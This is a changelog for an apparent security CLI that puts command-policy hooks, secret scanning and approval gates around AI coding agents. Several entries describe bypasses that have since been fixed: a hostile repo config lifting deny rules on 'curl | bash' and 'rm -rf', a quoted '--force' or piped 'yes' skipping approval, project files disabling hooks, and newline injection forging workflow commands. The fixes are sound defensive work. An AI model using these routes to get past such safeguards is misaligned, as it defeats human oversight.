- **A repo's `.rafter.yml` can no longer lower the machine owner's global command policy** (rf-adth, sable-nz4y). Policy discovery walks up from cwd to the git root, so on a repository the agent didn't write, `.rafter.yml` is attacker-controlled — and it previously replaced the owner's command policy wholesale. Nine lines of repo content (`mode: allow-all`, `blocked_patterns: []`, `require_approval: []`) could turn an explicitly deny-listed `curl | bash` from blocked into allowed, and demote `rm -rf`, `sudo rm`, and `git push --force` from approval to allowed. The always-on critical hard-block was never affected — this is about everything below it. The global config is now a floor: `blockedPatterns`/`requireApproval` union rather than replace, and `mode` is accepted from a project only when at least as strict. Delegating policy to a project is still possible via the owner-only `agent.commandPolicy.allowProjectOverride` flag in the *global* config, which a project cannot express.

## [0.10.1] - 2026-09-09

### Fixed

- **`rafter agent exec --force` no longer skips approval, and approval needs a person at a terminal** (rf-ss67, reported in the secbolt audit se-ezvc). `--force "<quoted command>"` ran any HIGH-tier command unprompted: the PreToolUse hook classified the quoted argument as prose, and `exec` then skipped its own prompt. `--force` is now a hidden no-op kept only so old invocations parse; a command that needs approval is prompted only when stdin is an interactive TTY and is otherwise denied, so a piped `yes` is not an approval either. `--dry-run`, which three shipped docs already advertised, now exists: it prints the verdict and runs nothing (exit 0 allowed, 1 blocked, 2 needs approval). The documented `-- <command>` form is accepted, with the words re-quoted so the classifier evaluates exactly what the shell would run. Both runtimes.

- **A transient 500 during scan polling no longer kills the run** (sable-l10k). An AppSumo customer's GitHub Actions build died on `Rafter scan poll failed: HTTP 500 — Failed to fetch report from storage: Object not found`. A report is not durable the instant a scan flips to `completed`, so a 5xx on that read is survivable — but every poll path treated any non-2xx as fatal, while the transport-error branch three lines above already retried. All three surfaces (the composite action, `rafter run`, `rafter get --interactive`) now retry transient failures with exponential backoff (2s/4s/8s/16s) before giving up, and the give-up message names the scan id, the `rafter get <id>` retry, and the dashboard instead of leaking storage-layer wording. Full contract in `shared-docs/CLI_SPEC.md`. Both runtimes; end-to-end CI coverage against a mock backend, so no API key or credits are needed to exercise it.
- **Python: a failed poll could be written out as if it were scan results** (sable-l10k). The mid-poll loop called `.json()` on the response without checking the status code, so a 500 carrying a JSON error body parsed cleanly, yielded no `status`, fell out of the loop, and was emitted as the scan payload with exit code `0`. A non-JSON error body raised an unhandled `JSONDecodeError`. Both now fail loudly. **Behavior change:** genuine non-transient mid-poll failures that previously exited `0` with an error payload on stdout now exit `1` — check any pipeline that consumed that output.
- **GitHub Action: a failed results fetch reported the scan as `completed`** (sable-l10k). The declared `status` output read only from the results step, which does not run when the fetch fails. Consumers gating on `status == 'completed'` saw a clean scan, and the artifact upload published the error body as `rafter-results.json`. Both give-up paths in the results fetch now record `status=unreadable`, and the artifact upload is gated on a successful results fetch.
- **GitHub Action: server-controlled error text is sanitized before it reaches workflow commands** (sable-l10k). A response body containing a newline could forge `::error::`, `::add-mask::`, or `::stop-commands::` annotations. Error text from the API is now stripped of newlines and length-capped at every site that echoes it, and the server-supplied `scan_id` is rejected unless it matches `^[A-Za-z0-9_-]+$` before it reaches `$GITHUB_OUTPUT` (where a newline would forge step outputs, including `status=completed`).
- **GitHub Action: an unreachable API is reported as unreachable** (sable-l10k). Transport errors retried on a flat 10s interval without counting toward the failure budget, so a bad `rafter-url` or a down backend burned the whole `timeout-minutes` window and then reported `Scan did not complete within N minutes` — a timeout message for a DNS failure. They now share the same retry budget and exit with `status=unreachable`.

### Changed

- **`timeout-minutes` on the GitHub Action is now a wall-clock deadline**, not a poll count. Previously the action ran `timeout-minutes * 6` polls, each costing 10s *plus* API latency, so a slow API pushed real elapsed time past the documented budget. It is now enforced as a real deadline. **This can fail workflows that were relying on the overrun** — if a scan sits near the boundary, raise `timeout-minutes`.
- `rafter get <scan_id>` (without `--interactive`) now retries transient failures too. It is the command the poll loop's give-up message recommends, so a remedy defeated by the same transient failure it is recommended for was not a remedy.
- HTTP requests on the poll and results paths now carry connect/read timeouts (`--connect-timeout 10 --max-time 60` for curl, 30s for axios), so a hung server cannot stall inside a request that the retry loop only checks between attempts.

## [0.10.0] - 2026-07-29

### Added

- Live-tested against production before release, which surfaced and fixed: `--format md` now fails with a clear error instead of silently returning JSON (the Sites API has no markdown representation yet); MCP `sites_scan` now rejects being given both `projectId` and `url` instead of silently preferring `projectId`; a double-slash in constructed request URLs; and unreachable per-status default error messages.

## [0.9.1] - 2026-07-21

### Added

- **Opt-in approval gate for paid Plus scans** (sable-9ddf). New `scan.plus_requires_approval` config flag (`.rafter.yml` or global `~/.rafter/config.json`), **off by default** so existing behavior is unchanged. When enabled, `rafter run --mode plus` (and the `rafter scan` / `rafter scan remote` aliases) requires explicit confirmation before spending credits: it prompts `[y/N]` on a TTY and refuses in a non-interactive/agent context with new exit code `5` unless `--yes` (`-y`) or `RAFTER_CONFIRM=1` is passed. Fast scans are never gated. Precedence is additive (OR) — a project `.rafter.yml` can turn the gate *on* but can never turn *off* a gate the machine owner enabled globally, so a hostile repo can't silently re-open the credit-burn hole. The rafter agent skill and injected instruction block now tell agents Plus is a paid tier and to ask the user before running it. Node + Python, tests in both suites. Addresses an external user whose agent auto-ran a Plus scan and consumed credits without asking.
- **SendGrid API Key secret pattern** (#24). New `SG\.[a-zA-Z0-9_-]{22}\.[a-zA-Z0-9_-]{43}` detection pattern (severity `critical`) added to the built-in regex scanner in both Node and Python, with tests in each suite. Thanks to @perez-eduardo for the contribution.

## [0.9.0] - 2026-07-08

### Added

- **Native OpenCode support** (sable-l8e5). `rafter agent init --with-opencode` registers the Rafter MCP server in OpenCode's config (`~/.config/opencode/opencode.json`, `mcp` block with `type: "local"`), and OpenCode is auto-detected on init. First-class platform support now spans 10 agents. Node + Python parity, with a `recipes/opencode.md` guide.
- **Multi-provider remote scan** (sable-w79q). `rafter run` now infers the git remote's provider — GitLab, Gitea (`codeberg.org` / `*.gitea.io`), and Bitbucket, in addition to GitHub — and sends an additive `provider` + `repo_url` in the scan request. New optional `--provider` / `--repo-url` overrides. **Fully backward-compatible:** GitHub scans send a byte-identical request (no new fields). Non-GitHub scanning additionally depends on backend rollout.
- **DigitalOcean Personal Access Token secret pattern** (#26, #189). New `dop_v1_[a-f0-9]{64}` detection pattern (severity `critical`) added to the built-in regex scanner in both Node and Python, with tests in each suite. Thanks to @Minh-Nguyen-2k7 for the contribution.

## [0.8.10] - 2026-06-28

### Changed

- **Claude Code `PostToolUse` hook matcher narrowed from `.*` to `Bash|Write|Edit|MultiEdit`** (Node + Python, sable-h0ah). `rafter agent init --with-claude-code` (and `rafter agent enable claude-code.hooks`) previously registered the `rafter hook posttool` redaction hook with a catch-all `.*` matcher, so it fired after **every** Claude Code tool call — including `Read` and MCP tools, which never produce secrets to redact — adding latency to every operation. The matcher now targets only the tools whose output is worth scanning: shell output (`Bash`) and file writes (`Write`/`Edit`/`MultiEdit`). PreToolUse matchers are unchanged. Codex (`.*` PostToolUse) and Gemini (`.*` AfterTool) have the same broad-matcher latency issue and are tracked separately for platform-correct narrow matchers.

### Fixed

- **Hooks tolerate harness-appended flags** (#180). `rafter hook pretool` / `posttool` read their input from **stdin**, so they now ignore unknown options and extra positional arguments that an agent platform appends to the hook command — e.g. Claude Code adds `--hook-json <data>`. Such extras are discarded rather than erroring; declared options like `--format` are still parsed normally.

### Security

- **Dependency CVE updates** (sable-qsig). Bumped vulnerable (mostly transitive) dependencies past their fixed versions via pnpm workspace overrides + a re-lock: axios 1.13.6→1.18.1, hono 4.12.8→4.12.27, tar→7.5.17, js-yaml→4.3.0, plus fast-uri, path-to-regexp, form-data, follow-redirects, ip-address, qs, and brace-expansion. Python direct-dep floors raised (`requests`, `urllib3`, `python-dotenv`); transitive Python bumps tracked separately. No CLI behavior change.
- **Hardened remote-skill tarball extraction** (sable-qsig). `rafter skill review` / install now extracts only regular files and directories from a fetched npm tarball, skipping symlink/hardlink/device members that a malicious archive could use to redirect a later write outside the destination — defense-in-depth atop the existing zip-slip path check.

## [0.8.9] - 2026-06-20

### Added
- **Opt-in `--deep` skill-review engine** (sable-7g7). `rafter skill review <path|dir|github:/gitlab:/npm:|--installed> --deep` (alias `--engine skill-scanner`) couples Cisco AI Defense's `skill-scanner` as a deeper pass — prompt injection, taint/dataflow exfiltration, YARA, and `.pyc` integrity — the blind spots the deterministic quick scan structurally cannot see. **Couple, not swap:** the zero-dependency quick scan stays the default; deep results attach a `deepScan` block (top-level for a single skill, per-skill for multi-skill / `--installed`), and only `critical`/`high`/`medium` deep findings are actionable (escalate severity + flip the exit code). **Offline analyzers only** — the argv never enables `--use-llm`/`--use-virustotal`/`--use-aidefense`/`--use-behavioral`, enforced by a `FORBIDDEN_FLAGS` test in both runtimes, so a regression that turns on a network analyzer fails CI. The engine is a heavy third-party package and is **not bundled**: the first `--deep` run offers to install it interactively (isolated, version-pinned `uv tool install`, pip `--user` fallback), or set it up ahead of time with `rafter agent update-skill-scanner` / `rafter agent init --with-skill-scanner`, and remove it with `rafter agent remove-skill-scanner`. Node + Python parity (both shell out to the same external CLI and parse identical JSON, mirroring the betterleaks pattern). `rafter agent audit-skill --deep` remains as a deprecated back-compat alias. Security-reviewed: list-form subprocess (no shell), version-pinned installer, untrusted skill paths passed as single argv elements.

### Fixed
- **Hardened `RAFTER_API_KEY` handling** (sable-q9to). Three credential gaps closed across Node + Python: (1) `~/.rafter/config.json` is now written `0600` (dir `0700`) and an existing looser-perm file is tightened on the next write; (2) `config show`/`get`/`set`, the MCP `get_config` tool, and the `rafter://config` / `rafter://policy` resources now **redact** values under credential-named keys (`api_?key|token|secret|password|credential` → `abcd****`) at every render path — the stored config is never mutated; (3) a key persisted via `rafter agent config set backend.apiKey` is now read as the lowest-precedence source (`--api-key` flag > `RAFTER_API_KEY` env > global config). Trust boundary verified: the config fallback is read only from the **global** config (`get` → `load`, never `loadWithPolicy`), so a hostile project-local `.rafter.yml` cannot inject a key that redirects scans to another account. `rafter-secure-design` run before coding.

### Changed
- **Pinned the `.rafter.yml` `ignore` matching contract in `CLI_SPEC.md`** (sable-eltr). The glob semantics are now specified exactly — `*` stays within a path segment, `**` crosses segments, bare patterns match the basename, relative globs auto-anchor anywhere — replacing the vague (and slightly inaccurate) "minimatch (Node) / fnmatch (Python)" wording. `rules` selectors now documented as matching a finding's **rule name or rule id** (case-insensitively). These semantics are honored identically by the local CLI engines and the remote `rafter run` backend, which adopted the CLI's matcher (rafter-backend ra-a8j, in response to rafter-cli#166) — so a suppression that works locally now works remotely. `suppress_finding` tool descriptions updated to match.



### Added
- **MCP `suppress_finding` tool** (sable-bjl). Agents and MCP clients can now triage a false positive directly through the MCP instead of hand-editing config. The tool persists an `ignore` rule (path glob, optional rule names, reason) into the project `.rafter.yml`, mirroring the loader's resolution precedence and creating a canonical dotfile at the git root when none exists. The merge is idempotent — re-suppressing the same path+rules scope updates the reason in place (order-insensitive) rather than appending a duplicate. Suppressed findings still surface under `_suppressed` in scan output, so the decision stays reviewable and version-controlled. This is the 7th MCP tool; Node + Python parity, with unit tests for the writer (create/append/update-in-place/dedup/empty-guard) and tool-registration assertions in both suites. Security-reviewed (CWE Top 25): the write target derives only from policy-file resolution, never from user input (no path traversal); YAML is read via safe loaders and written from structured objects (no injection); existing config is preserved.

### Changed
- **Finding-triage docs point to `.rafter.yml` + the new MCP tool** for suppression, and the previously documented-but-unimplemented inline `// rafter-ignore:` directive has been removed (product decision: not building it). See https://docs.rafter.so/suppression.

## [0.8.6] - 2026-06-13

### Added
- **Config-driven hook off-switch** (sable-bnl). The PreToolUse hook can now be disabled at runtime without uninstalling it — `RAFTER_DISABLE_HOOKS` (whole hook), `RAFTER_DISABLE_SECRET_SCAN`, and `RAFTER_DISABLE_COMMAND_POLICY` env vars (`1`/`true`/`yes`/`on` = off; `0`/`false` = force-on), or the global `~/.rafter/config.json` `agent.hooks.{enabled,secretScan,commandPolicy}` keys. Env overrides global; default enabled; a corrupt config or unrecognized value fails safe to enabled. **Honored only from these trusted, machine-owner-owned sources — never from project-local `.rafter.yml`** (a `rafter-secure-design` trust-boundary decision): otherwise cloning a hostile repo that ships `hooks: { enabled: false }` would silently disable a victim's secret scanning and command interception. `rafter agent status` (and `--json` `hook_control`) now report the effective state and which source set it. Node + Python, with cross-runtime parity tests including the security negative (a project-local disable attempt is ignored).
- **`shared-docs/CONFIG.md`** — consolidated, code-verified reference for the global (`~/.rafter/config.json`) and project (`.rafter.yml`) config layers: full key sets, the trust boundary, and a toggle matrix mapping every on/off switch to the code that enforces it.

### Fixed
- **CWE-367 TOCTOU in the betterleaks scanner** (sable-t0q). `betterleaks.ts` built its temp report path from a predictable `Date.now()` name in the shared tmpdir; replaced with `fs.mkdtempSync` (a private `0700` dir, created atomically) plus best-effort cleanup in `finally` (which also fixes prior temp-file leaks on error paths). Brings Node to parity with Python's existing `tempfile.TemporaryDirectory`.

### Notes
- Audit (sable-59s) surfaced that `agent.outputFiltering.redactSecrets` / `blockPatterns` are validated but **not enforced** at runtime (the PostToolUse hook always redacts) — tracked as sable-y2z; documented as a known gap in `CONFIG.md`.

## [0.8.5] - 2026-06-10

### Fixed
- **`hook pretool` staged-commit scan now honors `.rafter.yml` (matches `rafter secrets`)** (sable-55u). User report: `rafter hook pretool` blocked a `git commit` with "1 secret(s) detected in 1 staged file(s)" while `rafter secrets --staged` reported zero, on a 24-file diff with a large `package-lock.json`. Root cause: the hook's staged-file scan (and its `Write`/`Edit` content scan) ran `RegexScanner` directly on the raw files with **no config** — no custom patterns, no `scan.exclude_paths`, no `ignore` suppressions — so it phantom-blocked on a patterns false positive the CLI would have suppressed or excluded. (The user's "`rafter secrets` → zero" was a separate, now-fixed stale-betterleaks false negative — sable-o4k/sable-j85 — and the "not an array" warning is a CLI-path red herring: the hook never invokes betterleaks.) The hook now loads the policy-merged config via `ConfigManager.loadWithPolicy()` and applies the same `collectSuppressions → applyExcludePaths → applySuppressions` pipeline as `scan` before counting, so hook and CLI agree. The hook stays patterns-only by design (it runs on every tool call and must stay fast), which means betterleaks version skew can never affect it. Two UX improvements folded in: (1) the deny reason and audit log now name each offending `file:line — Pattern` instead of a bare count; (2) the reason notes the hook is pattern-only and points at `rafter secrets --staged` / an `exclude_paths`/`ignore` rule for false positives. Node + Python.

### Changed
- **`auto` scan mode now runs BOTH engines and unions the findings** (sable-j85, architectural fix for sable-h2y). Previously `auto` picked betterleaks whenever the binary was on disk and never also ran the patterns engine — so installing betterleaks could *narrow* coverage: betterleaks 1.1.x does not detect AWS access keys (`AKIA…`), and in `auto` mode those keys went unreported the moment the binary was present. `rafter secrets` / `scan local` (and the `scan_secrets` MCP tool) now run both engines whenever betterleaks is usable and union the results, deduplicating by `(file, line, matched text)`. When both engines flag the same secret the betterleaks rule-id is kept and both are recorded. Each finding in JSON output carries a new `engines` attribution array (`["betterleaks"]`, `["patterns"]`, or both); explicit `--engine betterleaks` / `--engine patterns` stay single-engine and omit it. `auto` still degrades to patterns-only when betterleaks is absent or a stale binary can't be refreshed (sable-o4k). Acceptance: a default-engine scan now catches an `AKIA…` key betterleaks misses. Performance: the default scan runs two engines instead of one (the regex walk overlaps the betterleaks subprocess); correctness is the goal. Node + Python.

### Added
- **Auto-update a stale managed betterleaks binary at scan time** (sable-o4k). A leftover `~/.rafter/bin/betterleaks` from an older rafter (a gitleaks-8.x install from before the rename, or an older betterleaks) runs `version` fine but emits a JSON report shape the current parser rejects — the parser returned `[]` with only a stderr warning, so the default `--engine betterleaks` path silently reported **zero findings** for anyone upgrading from `<0.8` to `>=0.8`. `rafter secrets` / `scan local` now detect a stale managed binary at engine-selection (reported version doesn't contain the pinned `BETTERLEAKS_VERSION`) and auto-update it to the pinned version before scanning. Default on; opt out with `--no-auto-update` or `scan.auto_update_betterleaks: false` (e.g. CI that provisions its own binary) — either disables it. In an interactive TTY the update is confirmed first. If the update is disabled, declined, or fails, the scan degrades to the patterns engine and prints a one-line CTA (`rafter agent update-betterleaks`) instead of a silent zero. Only the rafter-managed binary is auto-updated; a stale binary on `PATH` (which we can't safely overwrite) now warns with the same CTA via the parser. Node + Python.

### Changed
- **Purge remaining user-facing deprecated-alias references** (sable-8vh). `rafter secrets` is the canonical local secret-scan command; `rafter scan local` and `rafter agent scan` remain back-compat aliases (`agent scan` warns at runtime, `scan local` stays a quiet hidden alias to avoid breaking migrated CI). This pass mops up the last user-facing surfaces that still taught a deprecated form: `python/README.md` quick-reference (taught `rafter agent scan`), the `Dockerfile` usage comments, and `demo.tape`. README, recipes, and `CLI_SPEC.md` were already canonical. No code or behavior change.

## [0.8.4] - 2026-06-01

### Fixed
- **`rafter secrets` now honors `.rafter.yml scan.exclude_paths` on both engines** (#152, sable-yz0). Customer report: planting fake secrets in three `scan.exclude_paths` entries AND a non-excluded path → all three got flagged, `exclude_paths` silently ignored. Two root causes: (1) `BetterleaksScanner.scanDirectory()` never received `excludePaths`, so the `auto`-engine happy-path (the default when the binary is on disk) silently dropped customer policy; (2) the patterns engine's walker only matched entries against single directory NAMES (`entry.name`), so multi-segment paths like `components/common/Mermaid.tsx` got no filtering at all. Fix: post-filter chokepoint after both engines (and `--staged` / `--diff` modes) with path-aware semantics — exact path, directory-prefix (trailing `/` normalized), dir-name-anywhere (preserves the historical walker behavior for `node_modules`-style entries), and globs via minimatch (Node) / fnmatch (Python). Customer's exact repro now passes on both engines.

### Changed
- **CLI reads `.rafter/config.yml` indefinitely + accepts backend's flat-shape schema** (#154, sable-c1c). The cloud scanner (`rafter-backend`) reads policy at `.rafter/config.yml` (subdir + `config.yml`) with `exclude_paths` / `custom_patterns` flat at the top level, while the CLI canonical is `.rafter.yml` with `scan.*` nested. Customers writing either shape used to get honored by only one tool. CLI now reads all four candidates in precedence order (`.rafter.yml` → `.rafter.yaml` → `.rafter/config.yml` → `.rafter/config.yaml`) and accepts both schemas in either file — nested `scan.*` wins over top-level on collision. No deprecation; backend's file path stays a first-class location. Backend pairs this with `.rafter.yml` fallback + `scan.*` schema compat on their side to complete the bilateral alignment.

### Added
- **Hermes platform support** (#151, sable-gyw). `rafter agent init --with-hermes` merges the Rafter MCP server into `~/.hermes/config.yaml` under `mcp_servers.rafter` (snake_case, distinct from Cursor/Windsurf's `mcpServers` camelCase). Existing servers and other top-level YAML keys are preserved. Recipe at `recipes/hermes.md`. MCP-only v0 — hook surface deferred pending Hermes documenting one, mirroring how Gemini and Continue.dev were initially shipped. Brings the supported-platforms list to nine.
- **`rafter agent status --json`** (#153). Reports installed state, version, detected agents, installed git hooks, scanner availability, and config / audit paths. Schema documented in `shared-docs/CLI_SPEC.md`.

## [0.8.3] - 2026-05-31

### Changed
- **`github-action/` cloud variant: `severity-threshold` default is now `none` (report-only)** (#148). Previously a fresh install with no `severity-threshold` set would fail the build on any critical/high finding — so first-install on a real repo almost always broke CI on day one, the worst possible first impression for a security tool. The default now matches Snyk / CodeQL / Semgrep: scan completes, findings post as a PR comment, SARIF uploads to the Security tab, but the workflow exits 0 regardless of severity. When findings exist under the report-only default, the PR comment includes a one-line tip pointing to `severity-threshold: high` for opt-in enforcement. Workflows that set `severity-threshold` explicitly are unaffected. README updated with an "Enforce in CI (recommended after first scan)" example. Affects only the cloud-API action at `Raftersecurity/rafter-cli/github-action@…`; the root `Raftersecurity/rafter-cli@v…` local-secrets action is unchanged.

### Infrastructure
- `publish.yaml` migrated to npm Trusted Publishing (OIDC) — no more long-lived `NPM_TOKEN` (#142). Renamed `publish.yml` → `publish.yaml` to match npm's Trusted Publisher manifest, and added `--skip-existing` on the PyPI upload so retries of a partially-failed release no longer error on "File already exists" (#143).
- `node/package.json` now declares `repository` / `homepage` / `bugs` / `license` / `author` metadata so the npm listing renders sidebar links correctly (#145).
- Cursor recipe in the rafter SKILL `Setup` section now leads with `--local` for ephemeral / containerized setups (#147).

## [0.8.2] - 2026-05-26

### Changed
- **Local secrets scanner respects `.gitignore` by default.** `rafter secrets <dir>` (and the deprecated alias `rafter agent scan <dir>`) used to walk every file under the target directory regardless of `.gitignore`, surfacing findings in build outputs, vendored deps, and one-off scratch files that the repo had explicitly excluded. The directory walker now batches the candidate file list through `git check-ignore --stdin --no-index -z` inside the scan root's git work tree, so every gitignore semantic git itself supports — nested `.gitignore`, negations, `.git/info/exclude`, the configured global excludes file, the full pattern grammar — is honored exactly. Zero new dependencies. Scans against directories outside a git work tree (or with git missing) silently fall back to the prior behavior. Opt out with `--no-gitignore`. Honored by `rafter secrets`, `rafter agent scan`, and `rafter agent baseline create`. Betterleaks engine already honors `.gitignore` natively (gitleaks ancestry); this change brings the built-in pattern engine to parity. Node + Python.

## [0.8.1] - 2026-05-12

### Fixed
- **CI ClawHub publish auth + Node 22** (#101). The first post-0.8.0 publish failed with `Error: Not logged in. Run: clawhub login` on the `whoami` step — the assumption baked into the original ClawHub wiring that the CLI auto-reads `CLAWHUB_TOKEN` from env was wrong. Added an explicit `clawhub login --token "$CLAWHUB_TOKEN"` line before any `clawhub` call; the persisted token lives in the runner's ephemeral filesystem and is discarded when the job ends. Also bumped `setup-node` in the `publish-clawhub` job from 20 → 22 because clawhub's transitive dep `p-retry@8` requires Node ≥22 (Node 20 surfaced as an `EBADENGINE` warning in the failed run, but would have hit a real runtime error later).
- **Stale test diagnostic + obsolete assertions across the test suite.** rf-of20 (Claude Code sub-agent idempotency test: diagnostic now surfaces the actual divergence on failure), rf-b1hf (drop obsolete sub-docs mirror assertion in `brief.test.ts` — sub-docs no longer ship under skills root), rf-ax2p (e2e regex updated to match the wrapped "Secrets only" help text). Cross-runtime parity tests + the comprehensive test suite updated for the rf-0pch wrapped-JSON shape and to use `rafter secrets` in place of the deprecated `rafter scan local` alias.
- **rc-bc9: deleted `node/.claude/skills/`.** A stale development copy of the skill content that drifted from the canonical `node/resources/skills/`. Removing it eliminates the drift class entirely; the resources tree is the single source of truth.

## [0.8.0] - 2026-05-10

### Changed
- **Secret-scanning engine migrated from gitleaks to betterleaks** (Node + Python, rc-ksy / rc-963). [Betterleaks](https://github.com/betterleaks/betterleaks) v1.1.2 is the gitleaks successor maintained by the same authors. JSON report shape is unchanged; what changed is the binary, the CLI subcommand (`detect --no-git -s` → `dir <path>`), the release URL, and the checksum filename.
  - **Breaking:** the legacy CLI surface has been removed entirely. `--with-gitleaks`, `--engine gitleaks`, and `rafter agent update-gitleaks` now error out (unknown option / invalid engine / unknown command). Use `--with-betterleaks`, `--engine betterleaks`, and `rafter agent update-betterleaks`. **This is the reason for the 0.8.0 minor bump on a 0.x line.**
  - **Soft landing for existing installs:** `rafter agent verify` and `rafter agent status` continue to detect a leftover `~/.rafter/bin/gitleaks` (or `gitleaks` on PATH) and emit "legacy gitleaks at X — run: rafter agent update-betterleaks" instead of a confusing "not found". Verify exits 0 in this case (was a hard fail before this fix).
  - **Supply-chain hardening:** SHA256 hashes for the bundled `BETTERLEAKS_VERSION` are pinned in source, so the default install no longer trusts the release-page `checksums.txt` to authenticate itself. Tar/zip extraction now rejects symlink/hardlink/device entries (mitigates a malicious-release symlink-redirect that the subsequent `chmod +x` would have followed). Downloads refuse non-https URLs. The optional `--version` flag is validated against `^[A-Za-z0-9._-]+$` to neutralize URL injection. Targets passed to betterleaks are preceded by `--` so a path beginning with `-` isn't parsed as a flag.
  - Internal renames: `GitleaksScanner` → `BetterleaksScanner`, `*_gitleaks` methods → `*_betterleaks`, `GITLEAKS_VERSION` → `BETTERLEAKS_VERSION`. New tests cover pinned-hash table completeness, `--version` validation, non-https refusal, and the alias-removal contract.
- **Purge user-facing `scan local` references** (rc-dmp). The Commander/Typer subcommand was already hidden behind `rafter secrets` — this pass mops up the surfaces that still recommended the alias: `.pre-commit-hooks.yaml` (3 hook entries), `fixtures/vulnerable-repo/README.md` demo commands, `node/.claude/skills/*` dev copies (9 refs), `node/src/commands/issues/from-scan.ts` `--from-local` help text, and `shared-docs/CLI_SPEC.md` baseline example. Alias plumbing, internal comments, and the alias-test path are intentionally retained for backward compat.

### Added
- **`rafter agent init --dry-run`** (Node + Python, rf-hrtd). Prints every file path the command would create, modify, or download — without making any changes. Lists the always-written `~/.rafter/config.json` and bin/patterns dirs, then per-enabled-platform sections (Claude Code, Codex, Gemini, Cursor, Windsurf, Continue.dev, Aider, OpenClaw) with file paths and short notes about what each write contains. Optional Betterleaks binary download is listed as `DOWNLOAD`. The plan is built from the same resolved `want_*` / `has_*` booleans the install path uses, so the listing mirrors what would actually run. Three new Node tests + three new Python tests confirm `--dry-run` writes nothing (not even the always-create `~/.rafter/config.json`) and lists every section under `--local --all`. Closes the rf-v85b P0-1 review concern: security-conscious adopters can preview every edit before accepting.
- **ClawHub auto-publish on release** (CI). `.github/workflows/publish.yml` now runs `clawhub skill publish` against the rafter-security SKILL.md after every `prod`-branch deploy. Skips on forks (gated on `secrets.CLAWHUB_TOKEN`); fails loudly on auth or publish errors on the canonical repo. `validate-release.yml` was extended to enforce that `version:` in both Node and Python copies of `rafter-security-skill.md` matches the package version — drift would silently ship a stale ClawHub release. OpenClaw users can now install rafter via `clawhub skill install rafter-security` as an alternative to `rafter agent init --with-openclaw`.

### Fixed
- **GitHub Action `finding-count` always 0** (rf-cfjc). The composite action's jq count query (`[.[].matches[]] | length`) errored on the wrapped JSON shape introduced in v0.7.7 (rf-0pch: `{_note, scan_mode, triage_applied, results: [...]}`) and silently fell through to `"0"`. Test Composite Action's `detect secrets in fixture` job had been failing on every push since betterleaks merged, even though the scanner was correctly detecting the AKIA fixture. Replaced with a type-aware query that handles both the wrapped object (current) and the bare array (older `version:` pins).
- **CI ClawHub publish handle** (#96). The actual ClawHub owner handle is `rafter`, not `raftersecurity`. Without this, the first real ClawHub publish would have failed with "owner not found".
- **README pre-commit rev pins** (rf-z6sv, #97). Both pre-commit examples in README.md were stuck at v0.7.1; bumped to track the latest published tag so new adopters get the rf-zfhj GitHub Action fix, the rf-zgwj OpenClaw ClawHub-shape fix, and the audit-log hash-chain hardening.

## [0.7.9] - 2026-05-08

### Fixed
- **GitHub Action `@v1` tag YAML parse error** (rf-zfhj). The `v1` major-version tag was stuck at a commit whose root `action.yml` had unquoted descriptions with embedded colons (`description: Path to scan for secrets (default: repository root)`), causing GitHub Actions to fail every PR run with `Mapping values are not allowed in this context`. `v1` now points at current main HEAD, which has the description-quoting fix and the `--fail-with-body` curl rewrite from PR #76.
- **CI `Validate Release` test-build job green** (rf-6s9l, rf-b9l8, rf-blvo). 13 Node tests across 4 files updated to match shape changes that already landed on main: rf-0pch (`rafter scan local --json` now wraps results in `{_note, scan_mode, triage_applied, results, _suppressed?}`), rf-d8s (`Suppression` gained a `source: ".rafterignore" | ".rafter.yml"` field), and rf-zgwj (OpenClaw skill install path moved to the canonical ClawHub `~/.openclaw/workspace/skills/rafter-security/SKILL.md`). Test-only changes; no production behavior shift.

### Changed
- **OpenClaw integration rebuilt as a ClawHub-shaped skill** (Node + Python, rf-zgwj). Previously rafter wrote a single markdown file at `~/.openclaw/skills/rafter-security.md` — a path OpenClaw never read at runtime. ClawHub auto-discovers skills from `<workspace>/skills/<name>/SKILL.md`. The new install:
  - Writes `~/.openclaw/workspace/skills/rafter-security/SKILL.md` (the canonical ClawHub path).
  - Adds the ClawHub-required top-level frontmatter (`name`, `description`, `version`) alongside the existing `openclaw:` runtime block. Now passes ClawHub's metadata schema check.
  - Migration: reinstall on top of the rafter ≤ 0.7.7 layout strips the legacy `~/.openclaw/skills/rafter-security.md`. Verify warns when only the legacy file is present and prints the migration command.
  - **Re-included in `--all`**: the rf-0lig demote is reverted because the new shape is what OpenClaw actually consumes. `--with-openclaw` still works as explicit opt-in.
  - Detection now uses `~/.openclaw/` (the platform root) instead of `~/.openclaw/skills/` (the no-longer-correct skills dir), so a fresh OpenClaw install is detected without needing a hand-installed skill.
  - Backed by 5 new Node tests in `openclaw-integration.test.ts` (canonical-path install, ClawHub frontmatter, legacy-strip migration, plus the existing 14) and 5 new Python tests in `TestInstallOpenClawSkill` + `TestCheckOpenClaw`. Recipe rewritten to match the new shape.

### Added
- **`docs/adding-a-platform.md` onboarding contract** (rf-o329 / rf-cia phase d). Single canonical doc for adding rafter integration to a new agent CLI / IDE: 5-question pre-flight (hooks, skills, instruction file, MCP, sub-agent), file-by-file checklist across both impls, decision tree per integration shape, dual-impl rule, verification gate (file-presence tests + `agent verify --probe`), and a worked example for a fictional "Cleo" platform. Documents known exceptions (OpenClaw category mismatch, Aider's read-only-context-only shape, no-hook-surface platforms). Linked from README "Documentation".

- **`rafter agent verify` — Python parity, Continue/Aider coverage, `--json`, and `--probe` runtime mode** (Node + Python, rf-65zg / rf-cia phase d). Verify is now 10 checks across all 8 supported platforms in both implementations:
  - **Python parity:** added `_check_gemini`, `_check_cursor`, `_check_windsurf` so Python now covers everything Node covers (was MCP-only / Claude-only before).
  - **Continue.dev + Aider:** new `checkContinueDev` (Node) / `_check_continue_dev` (Python) verifies the MCP entry. New `checkAider` / `_check_aider` reads `.aider.conf.yml` and confirms `RAFTER.md` is in `read:` AND on disk (rf-du2o-aware).
  - **`--json`:** emits a single JSON object (`checks[]` + `summary`) with stable `pass | warn | fail` status — intended for CI consumption. Schema documented in `shared-docs/CLI_SPEC.md`.
  - **`--probe`:** runtime probe for Claude Code that synthesizes a `PreToolUse` stdin payload with a known-dangerous sentinel command, invokes `rafter hook pretool`, and asserts `~/.rafter/audit.jsonl` recorded a `command_intercepted` entry for the sentinel. Catches the rf-luk-style "wrote file but the hook never fires" failure mode without driving Claude Code itself. Codex/Cursor/Gemini probes can be added in follow-ups using each platform's documented payload format.
  - The `Claude Code` and Python claude-hook check now substring-match the hook command, so `rafter hook pretool` and `<abs-path>/rafter hook pretool` (Python install style) both verify clean.

### Changed
